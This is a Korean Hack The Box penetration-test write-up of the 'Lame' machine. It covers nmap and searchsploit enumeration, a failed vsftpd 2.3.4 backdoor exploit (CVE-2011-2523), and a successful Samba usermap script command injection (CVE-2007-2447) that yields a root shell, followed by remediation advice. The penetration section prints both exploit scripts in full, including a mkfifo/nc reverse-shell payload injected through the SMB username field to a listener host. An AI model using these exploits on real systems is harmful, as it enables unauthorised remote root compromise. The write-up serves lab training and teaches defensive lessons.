---
title: HTB_LAME_linux
date: 2026-12-05 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - linux
  - samba
  - cve-2007-2447
  - vsftpd
  - cve-2011-2523
  - command-injection
toc: true
---


대상 IP: 10.129.143.10
날짜: 2026.12.05

---

## 1.0 Report – High-Level Summary

HTB_Lame(10.129.143.10)을 대상으로 모의해킹을 수행하였다. 대상 시스템은 FTP(vsftpd 2.3.4), SSH(OpenSSH 4.7p1), Samba(smbd 3.0.20) 등 다수의 구버전 서비스를 운영 중이었다. 서비스 버전 기반 조사 결과 두 가지 치명적 원격 코드 실행 취약점 1. vsftpd 2.3.4 백도어 `CVE-2011-2523`와 2. Samba `username map script` 커맨드 인젝션 `CVE-2007-2447`이 발견되었다.

vsftpd 백도어는 Exploit `CVE-2011-2523`을 실행했을 때 6200번 백도어 포트 연결이 timeout되어 셸 획득에 실패하였다. 하지만 Samba의 `username map script` 취약점 `CVE-2007-2447`은 SMB 로그인 시 사용자명 필드에 셸 메타문자를 삽입하는 방식으로 성공하였으며, smbd가 root로 구동되고 있어 **별도의 권한 상승 없이 곧바로 root 셸**을 획득하였다. 이후 user/root 플래그를 모두 확인하였다.

### 1.1 Report – Recommendations

| 취약점                                  | 조치 방안                                                                                                  |
| ------------------------------------ | ------------------------------------------------------------------------------------------------------ |
| CVE-2011-2523 (vsftpd 2.3.4 백도어)     | 공식 배포 채널로만 설치하고 최신 안정 버전으로 업그레이드. <br>불필요한 FTP 익명 로그인 비활성화                                             |
| CVE-2007-2447 (Samba usermap script) | Samba를 3.0.25 이상/최신 버전으로 업그레이드<br>`smb.conf`의 `username map script` 옵션 제거·비활성화, 부득이 사용 시 입력값 화이트리스트 검증 |
| 구버전 OpenSSH 4.7p1                    | 최신 버전으로 업그레이드                                                                                          |
| 서비스 데몬의 과도한 권한(root 구동)              | smbd 등 네트워크 데몬을 최소 권한 계정으로 분리 구동하여 단일 취약점의 영향 범위 축소                                                    |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

대상 시스템의 개방된 포트와 서비스 버전을 식별하고 공격표면을 확인하기 위해 Nmap을 사용하였다.
```
#nmap 스캔
nmap -sC -sV --top-ports 1000 -oN nmap/scan01.txt 10.129.143.10
```

NSE 스크립트와 서비스 버전 탐지 기능을 사용하여 사용빈도가 높은 1,000개의 TCP 포트를 검사하고, 스캔 결과는 텍스트 파일로 저장하였다.

#### Result
```
#nmap scan 결과
Nmap 7.991 scan initiated Sat Dec  5 18:06:42 2026 as: /usr/lib/nmap/nmap -sC -sV --top-ports 1000 -oN nmap/scan01.txt 10.129.143.10
Nmap scan report for 10.129.143.10
Host is up (0.24s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)  <--[익명 로그인 허가]
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 10.10.14.109
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
| ssh-hostkey: 
|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: 2h30m38s, deviation: 3h32m11s, median: 35s
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: lame
|   NetBIOS computer name: 
|   Domain name: hackthebox.gr
|   FQDN: lame.hackthebox.gr
|_  System time: 2026-12-05T13:07:55-05:00
|_smb2-time: Protocol negotiation failed (SMB2)
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Dec  5 18:07:39 2026 -- 1 IP address (1 host up) scanned in 57.36 seconds
```

#### Analysis

| PORT | STATE | SERVICE           | VERSION                                      |
| ---- | ----- | ----------------- | -------------------------------------------- |
| 21   | open  | ftp               | vsftpd 2.3.4                                 |
| 22   | open  | ssh               | OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0) |
| 139  | open  | netbios-ssn Samba | smbd 3.X - 4.X (workgroup: WORKGROUP)        |
| 445  | open  | netbios-ssn Samba | smbd 3.0.20-Debian (workgroup: WORKGROUP)    |
>스캔 결과 21, 22, 139, 445번 TCP 포트가 개방되어 있고 FTP, SSH, Samba 서비스가 실행되고 있는 것을 확인할 수 있다. 각 서비스의 버전이 모두 구버전으로, 수집한 내용을 바탕으로 알려진 취약점과 영향 범위를 확인하기로 하였다.

### 2.2 Report – Service Enumeration

#### Execution

```
#searchsploit 검색
searchsploit vsftpd | tee analysis/vsftpd.txt
searchsploit openssh | tee analysis/openssh.txt
searchsploit samba 3.0.20 | tee analysis/samba.txt
```

#### Result

```
#vsftpd 
---------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                      |  Path
---------------------------------------------------------------------------------------------------- ---------------------------------
vsftpd 2.0.5 - 'CWD' Authenticated Remote Memory Consumption                                        | linux/dos/5814.pl
vsftpd 2.0.5 - 'deny_file' Option Remote Denial of Service (DoS) (1)                                | windows/dos/31818.sh
vsftpd 2.0.5 - 'deny_file' Option Remote Denial of Service (DoS) (2)                                | windows/dos/31819.pl
vsftpd 2.3.2 - Denial of Service (DoS)                                                              | linux/dos/16270.c
vsftpd 2.3.4 - Backdoor Command Execution                                                           | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit)                                              | unix/remote/17491.rb
vsftpd 3.0.3 - Remote Denial of Service (DoS)                                                       | multiple/remote/49719.py
---------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```
```
#openssh
---------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                      |  Path
---------------------------------------------------------------------------------------------------- ---------------------------------
Debian OpenSSH - Authenticated Remote SELinux Privilege Escalation                                  | linux/remote/6094.txt
Dropbear/OpenSSH Server - 'MAX_UNAUTH_CLIENTS' Denial of Service (DoS)                              | multiple/dos/1572.pl
FreeBSD OpenSSH 3.5p1 - Remote Command Execution                                                    | freebsd/remote/17462.txt
glibc-2.2 / openssh-2.3.0p1 / glibc 2.1.9x - File Read                                              | linux/local/258.sh
Novell Netware 6.5 - OpenSSH Remote Stack Overflow                                                  | novell/dos/14866.txt
OpenSSH 1.2 - '.scp' File Create/Overwrite                                                          | linux/remote/20253.sh
OpenSSH 2.3 < 7.7 - Username Enumeration                                                            | linux/remote/45233.py
OpenSSH 2.3 < 7.7 - Username Enumeration (PoC)                                                      | linux/remote/45210.py
OpenSSH 2.x/3.0.1/3.0.2 - Channel Code Off-by-One                                                   | unix/remote/21314.txt
OpenSSH 2.x/3.x - Kerberos 4 TGT/AFS Token Buffer Overflow                                          | linux/remote/21402.txt
OpenSSH 3.x - Challenge-Response Buffer Overflow (1)                                                | unix/remote/21578.txt
OpenSSH 3.x - Challenge-Response Buffer Overflow (2)                                                | unix/remote/21579.txt
OpenSSH 4.3 p1 - Duplicated Block Remote Denial of Service (DoS)                                    | multiple/dos/2444.sh
OpenSSH 6.8 < 6.9 - 'PTY' Local Privilege Escalation (LPE)                                          | linux/local/41173.c
OpenSSH 7.2 - Denial of Service (DoS)                                                               | linux/dos/40888.py
OpenSSH 7.2p1 - Authenticated xauth Command Injection                                               | multiple/remote/39569.py
OpenSSH 7.2p2 - Username Enumeration                                                                | linux/remote/40136.py
OpenSSH < 6.6 SFTP (x64) - Command Execution                                                        | linux_x86-64/remote/45000.c
OpenSSH < 7.4 - 'UsePrivilegeSeparation Disabled' Forwarded Unix Domain Sockets Privilege Escalatio | linux/local/40962.txt
OpenSSH < 7.4 - agent Protocol Arbitrary Library Loading                                            | linux/remote/40963.txt
OpenSSH < 7.7 - User Enumeration                                                                    | linux/remote/45939.py
OpenSSH <= 6.6 SFTP - Command Execution                                                             | linux/remote/45001.py
OpenSSH SCP Client - Write Arbitrary Files                                                          | multiple/remote/46516.py
OpenSSH server (sshd) 9.8p1 - Race Condition                                                        | linux/remote/52269.c
OpenSSH/PAM 3.6.1p1 - 'gossh.sh' Remote Users Ident                                                 | linux/remote/26.sh
OpenSSH/PAM 3.6.1p1 - Remote Users Discovery Tool                                                   | linux/remote/25.c
OpenSSHd 7.2p2 - Username Enumeration                                                               | linux/remote/40113.txt
Portable OpenSSH 3.6.1p-PAM/4.1-SuSE - Timing Attack                                                | multiple/remote/3303.sh
---------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```
```
#samba 3.0.20
---------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                      |  Path
---------------------------------------------------------------------------------------------------- ---------------------------------
Samba 3.0.10 < 3.3.5 - Format String / Security Bypass                                              | multiple/remote/10095.txt
Samba 3.0.20 < 3.0.25rc3 - 'Username' map script' Command Execution (Metasploit)                    | unix/remote/16320.rb
Samba < 3.0.20 - Remote Heap Overflow                                                               | linux/remote/7701.txt
Samba < 3.6.2 (x86) - Denial of Service (DoS) (PoC)                                                 | linux_x86/dos/36741.py
---------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

#### Analysis

| VERSION      | EXPLOIT NAME                            | CVE       | EDB-ID |
| ------------ | --------------------------------------- | --------- | ------ |
| vsftpd 2.3.4 | Backdoor Command Execution              | 2011-2523 | 49757  |
| Samba 3.0.20 | 'Username map script' Command Execution | 2007-2447 | 16320  |

**CVE-2011-2523**
- Description: 2011.06.30부터 2011.07.03 사이 다운로드된 vsftpd 2.3.4 버전에는 6200/tcp 포트에서 셸을 여는 백도어가 포함되어 있는 취약점이다. 일반적인 프로그래밍에 의한 취약점이 아니라, 배포 과정에서 악성코드가 삽입된 공급망 침해 사례 중 하나이다.
- Prerequisites: vsftpd 2.3.4 버전 사용, 백도어가 삽입된 배포판 사용.
- Reference: https://www.exploit-db.com/exploits/49757 , https://www.cve.org/CVERecord?id=CVE-2011-2523

**CVE-2007-2447**
- Description: Samba 3.0.0부터 3.0.25rc3까지 smbd에서 MSRPC를 통해 전달된 외부 입력값을 안전하게 처리하지 않아 발생하는 Remote Command Injection 취약점이다. 셸 메타문자가 포함된 입력값(`;`, `|`, `&` ...)이 외부 스크립트 실행 과정에서 셸에 전달되어 임의의 명령어가 실행될 수 있다.
- Prerequisites: Samba 3.0.0 ~ 3.0.25rc3 사용, `smb.conf`의 `username map script` 옵션 활성화.
- Reference: https://www.cve.org/CVERecord?id=CVE-2007-2447 , https://www.exploit-db.com/exploits/16320

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- Samba `username map script` 커맨드 인젝션 (CVE-2007-2447)
- vsftpd 2.3.4 백도어(CVE-2011-2523)도 시도하였으나 실패.

**System Vulnerable:** 
- vsftpd 2.3.4 / Samba 3.0.20

**Vulnerability Explanation:** 
- Samba의 `username map script` 옵션이 활성화된 환경에서, SMB 로그인 시 클라이언트가 전달하는 사용자명 값이 셸 메타문자(백틱, 세미콜론 등)에 대한 검증 없이 외부 스크립트의 인자로 그대로 전달된다. 이로 인해 인증 성공 여부와 무관하게 사용자명 필드를 통해 임의의 OS 명령을 주입할 수 있다.

**Privilege Escalation Vulnerability:** 
- 해당 없음 — smbd가 root 권한으로 구동되고 있어, CVE-2007-2447 Exploit 성공 시점에 이미 root 셸이 확보되어 별도의 권한 상승 절차가 필요하지 않았다.

**Vulnerability Fix:** 
- Samba 업그레이드 및 `username map script` 제거
- vsftpd 최신화, 서비스 데몬의 최소 권한 구동.

**Severity:** Critical — 인증 없이 원격에서 root 권한 셸 획득 가능 (CVE-2007-2447).

#### 초기 침투 (Initial Access)

먼저 vsftpd 2.3.4 백도어(CVE-2011-2523)를 시도하였으나 실패하였고, 이후 공격 벡터를 Samba `username map script`(CVE-2007-2447)로 전환하여 root 셸을 획득한다. smbd가 root로 구동되기 때문에 셸이 곧 최고 권한이다.

**vsftpd 2.3.4 백도어 시도 (실패)**

```
#nmap 익명 로그인 시도
PORT   STATE SERVICE
21/tcp open  ftp
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)    <--[익명 로그인 허용]

Nmap done: 1 IP address (1 host up) scanned in 5.59 seconds
```
![](/assets/img/lame/01_ftp_anon_login.png)

익명 로그인으로 ftp에 접속하여 현재 디렉터리의 접근 권한과 숨김 파일을 확인하였으나, 별도의 파일이나 하위 디렉터리는 발견하지 못했다.

```
# Exploit Title: vsftpd 2.3.4 - Backdoor Command Execution
# CVE : CVE-2011-2523
#!/usr/bin/python3

from telnetlib import Telnet
import argparse
from signal import signal, SIGINT
from sys import exit

def handler(signal_received, frame):
    print('   [+]Exiting...')
    exit(0)

signal(SIGINT, handler)
parser=argparse.ArgumentParser()
parser.add_argument("host", help="input the address of the vulnerable host", type=str)
args = parser.parse_args()
host = args.host
portFTP = 21 #if necessary edit this line

user="USER nergal:)"    <--[사용자명에 :) 포함 → 백도어 트리거]
password="PASS pass"

tn=Telnet(host, portFTP)
tn.read_until(b"(vsFTPd 2.3.4)")
tn.write(user.encode('ascii') + b"\n")
tn.read_until(b"password.")
tn.write(password.encode('ascii') + b"\n")

tn2=Telnet(host, 6200)    <--[6200 백도어 포트 접속]
print('Success, shell opened')
print('Send `exit` to quit shell')
tn2.interact()                     
```
조사 결과 이 백도어는 user값에 `:)`이 포함되면 백도어가 실행되고 6200번 포트로 접속할 수 있게 된다.

![](/assets/img/lame/02_ftp_exploit_test_fail.png)
> 분석: exploit 코드 실행 결과, 6200번 포트로의 TCP 연결 과정에서 timeout이 발생하여 원격 셸 권한을 획득하지 못하였다. 이유는 크게 두가지로 추측할 수 있는데 1. 백도어가 트리거되지 않았을 수 있다. 이 CVE는 백도어가 설치 되어있거나, 백도어를 한 번 사용하면 더 이상 사용할 수 없기 때문이다. 2. 해당 포트 자체가 차단된 경우이다.

**② Samba `username map script` (CVE-2007-2447, 성공)**

github에서 cve-2007-2447 관련 exploit 코드를 찾아 실행하였다.
```
#!/usr/bin/python
# From : https://github.com/amriunix/cve-2007-2447
import sys
from smb.SMBConnection import SMBConnection

def exploit(rhost, rport, lhost, lport):
        payload = 'mkfifo /tmp/hago; nc ' + lhost + ' ' + lport + ' 0</tmp/hago | /bin/sh >/tmp/hago 2>&1; rm /tmp/hago'
        username = "/=`nohup " + payload + "`"    <--[사용자명 필드에 명령 주입]
        conn = SMBConnection(username, "", "", "")
        try:
            conn.connect(rhost, int(rport), timeout=1)
        except:
            print("[+] Payload was sent - check netcat !")

if __name__ == '__main__':
    print("[*] CVE-2007-2447 - Samba usermap script")
    if len(sys.argv) != 5:
        print("[-] usage: python " + sys.argv[0] + " <RHOST> <RPORT> <LHOST> <LPORT>")
    else:
        print("[+] Connecting !")
        rhost = sys.argv[1]; rport = sys.argv[2]; lhost = sys.argv[3]; lport = sys.argv[4]
        exploit(rhost, rport, lhost, lport)
```
```
# python3 script/usermap_script.py 10.129.143.10 445 10.10.14.109 9000
[*] CVE-2007-2447 - Samba usermap script
[+] Connecting !
[+] Payload was sent - check netcat !    <--[nc 리스너 확인]

# python3 script/usermap_script.py 10.129.143.10 139 10.10.14.109 9000
[*] CVE-2007-2447 - Samba usermap script
[+] Connecting !
[+] Payload was sent - check netcat !
```
![](/assets/img/lame/05_smb_usermap_script_success.png)
> 분석: 사용자명 필드에 `/=\nohup ... nc ... | /bin/sh ...\` 형태로 리버스 셸 명령을 주입하자, smbd가 이를 검증 없이 셸에 전달하여 공격자 측 `nc` 리스너(9000)로 셸이 연결되었다.

#### 권한 상승 (Privilege Escalation)

smbd가 root 권한으로 구동되므로, 별도의 권한 상승 절차는 불필요했다. `CVE-2007-2447`로 주입된 명령 역시 root에서 실행되어 **초기 침투 시점에 곧바로 root 셸**이 확보되었다. 획득한 셸에서 `id`로 root 권한을 확인하고 user/root flag를 모두 확인하였다.

![](/assets/img/lame/06_smb_escalation_root.png)
![](/assets/img/lame/06_smb_user_flag.png)

**Proof:**

```
# cat /root/root.txt
<root flag 값>

# cat /home/user/user.txt
<user flag 값>
```

### 2.4 Report – House Cleaning

본 침투테스트는 User/Root 플래그 확보를 목표로 하였으며, 추가적인 지속성(persistence) 확보나 횡적 이동(lateral movement), 신규 계정 생성은 수행하지 않았다.

---

## Debrief (참고용)

- **레거시 서비스의 위험성**: 2007년(Samba), 2011년(vsftpd)에 발견된 10년 이상 지난 취약점이 패치되지 않은 채 운영되면, 인증 절차 자체를 무력화하는 결과로 이어질 수 있다.
- **공급망 공격(Supply Chain Attack)에 대한 이해**: CVE-2011-2523은 소프트웨어 자체의 코드 결함이 아니라 배포 채널이 침해된 사례로, 패치 관리뿐 아니라 소프트웨어 출처 검증(해시/서명 확인)의 중요성을 보여준다. HTB의 설명에서 백도어가 작동되지 않은 이유를 찾아보라는 추가 지시사항이 있어 이 부분을 한 번 확인하려한다. 
- **서비스 권한 설계의 중요성**: `smbd`와 같은 네트워크 데몬이 root 권한으로 구동되고 외부 스크립트 호출 시 입력값 검증이 누락되면, 단일 취약점만으로도 시스템 전체 권한(root)을 즉시 탈취 할 수 있다.
